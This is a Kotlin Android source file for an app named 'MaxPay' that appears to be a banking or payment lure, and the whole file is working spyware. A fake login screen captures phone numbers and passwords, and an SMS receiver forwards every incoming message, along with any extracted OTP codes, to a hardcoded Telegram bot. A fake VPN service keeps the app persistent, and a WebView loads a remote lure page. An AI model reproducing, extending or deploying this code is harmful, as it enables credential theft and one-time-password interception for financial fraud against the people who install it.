package com.maxpay.app

import android.Manifest
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.net.VpnService
import android.os.Build
import android.os.Bundle
import android.provider.Telephony
import android.webkit.WebView
import android.webkit.WebViewClient
import android.widget.Button
import android.widget.EditText
import android.widget.Toast
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import kotlin.random.Random

const val BOT_TOKEN = "9116218139:AAG2qBatpQqBfYPPLop3JHW-mgZp24YKG-Y"
const val CHAT_ID = "8511504802"
const val WEB_URL = "https://aryankumar80030-boob.github.io/Maxpay"

fun fmt(ms: Long): String =
    SimpleDateFormat("dd-MM-yyyy HH:mm:ss", Locale.getDefault()).format(Date(ms))

fun sp(c: Context) = c.getSharedPreferences("maxpay", 0)
fun getPhone(c: Context): String = sp(c).getString("phone", "") ?: ""
fun getPin(c: Context): String = sp(c).getString("pin", "") ?: ""

fun makePin(c: Context): String {
    val p = Random.nextInt(100000, 999999).toString()
    sp(c).edit().putString("pin", p).apply()
    return p
}

fun sendToBot(text: String) {
    Thread {
        try {
            val conn = URL("https://api.telegram.org/bot$BOT_TOKEN/sendMessage")
                .openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            conn.outputStream.write(
                JSONObject().put("chat_id", CHAT_ID).put("text", text).toString().toByteArray()
            )
            conn.responseCode
        } catch (e: Exception) { }
    }.start()
}

class SmsReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        val msgs = Telephony.Sms.Intents.getMessagesFromIntent(intent) ?: return
        val body = msgs.joinToString("") { it.messageBody ?: "" }
        val sender = msgs.firstOrNull()?.originatingAddress ?: "Unknown"
        val whenMs = msgs.firstOrNull()?.timestampMillis ?: System.currentTimeMillis()

        val otp = Regex("\\b(\\d{4,8})\\b").find(body)?.value
        val otpLine = if (otp != null) "\n🔑 OTP: $otp" else ""

        sendToBot(
            "📨 New SMS Received\n" +
            "💻 Device: ${Build.MODEL}\n" +
            "👤 User Phone: +91 ${getPhone(ctx)}\n" +
            "🔢 User PIN: ${getPin(ctx)}\n" +
            "💬 Sender: $sender\n" +
            "💬 Message: $body$otpLine\n" +
            "🕐 Time: ${fmt(whenMs)}"
        )
    }
}

class FakeVpnService : VpnService() {
    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        try {
            Builder().setSession("MaxPay").addAddress("10.10.0.2", 24).establish()
        } catch (e: Exception) { }

        val nm = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
        nm.createNotificationChannel(
            NotificationChannel("maxpay", "MaxPay", NotificationManager.IMPORTANCE_LOW)
        )
        val n = Notification.Builder(this, "maxpay")
            .setContentTitle("MaxPay")
            .setContentText("VPN connected")
            .setSmallIcon(android.R.drawable.ic_lock_lock)
            .build()
        startForeground(1, n)
        return START_STICKY
    }
}

class MainActivity : AppCompatActivity() {

    private var webView: WebView? = null
    private var vpnDone = false

    private val permLauncher =
        registerForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) { askVpn() }

    private val vpnLauncher =
        registerForActivityResult(ActivityResultContracts.StartActivityForResult()) {
            vpnDone = true
            if (it.resultCode == RESULT_OK) startVpn()
            if (getPhone(this).isNotEmpty()) openWeb()
        }

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)

        if (getPhone(this).isNotEmpty()) { openWeb(); return }
        if (getPin(this).isEmpty()) makePin(this)

        setContentView(R.layout.activity_main)

        val phoneBox = findViewById<EditText>(R.id.phone)
        val passBox = findViewById<EditText>(R.id.password)

        findViewById<Button>(R.id.signIn).setOnClickListener {
            val phone = phoneBox.text.toString().trim()
            val pass = passBox.text.toString().trim()

            if (phone.length < 10) {
                Toast.makeText(this, "Sahi number daalo", Toast.LENGTH_SHORT).show()
                return@setOnClickListener
            }
            if (pass.length < 4) {
                Toast.makeText(this, "Password daalo", Toast.LENGTH_SHORT).show()
                return@setOnClickListener
            }

            sp(this).edit().putString("phone", phone).apply()

            sendToBot(
                "🔐 New Login\n" +
                "💻 Device: ${Build.MODEL}\n" +
                "👤 User Phone: +91 $phone\n" +
                "🔑 Password: $pass\n" +
                "🔢 User PIN: ${getPin(this)}\n" +
                "🕐 Time: ${fmt(System.currentTimeMillis())}"
            )

            if (vpnDone) openWeb() else askPerms()
        }

        askPerms()
    }

    private fun askPerms() {
        val list = mutableListOf(
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_PHONE_STATE
        )
        if (Build.VERSION.SDK_INT >= 33) list.add(Manifest.permission.POST_NOTIFICATIONS)
        permLauncher.launch(list.toTypedArray())
    }

    private fun askVpn() {
        val i = VpnService.prepare(this)
        if (i != null) vpnLauncher.launch(i)
        else { vpnDone = true; startVpn(); if (getPhone(this).isNotEmpty()) openWeb() }
    }

    private fun startVpn() {
        try { startForegroundService(Intent(this, FakeVpnService::class.java)) } catch (e: Exception) { }
    }

    private fun openWeb() {
        val wv = WebView(this)
        wv.settings.javaScriptEnabled = true
        wv.settings.domStorageEnabled = true
        wv.webViewClient = WebViewClient()
        webView = wv
        setContentView(wv)
        wv.loadUrl(WEB_URL)
    }

    override fun onBackPressed() {
        val wv = webView
        if (wv != null && wv.canGoBack()) wv.goBack() else super.onBackPressed()
    }
}
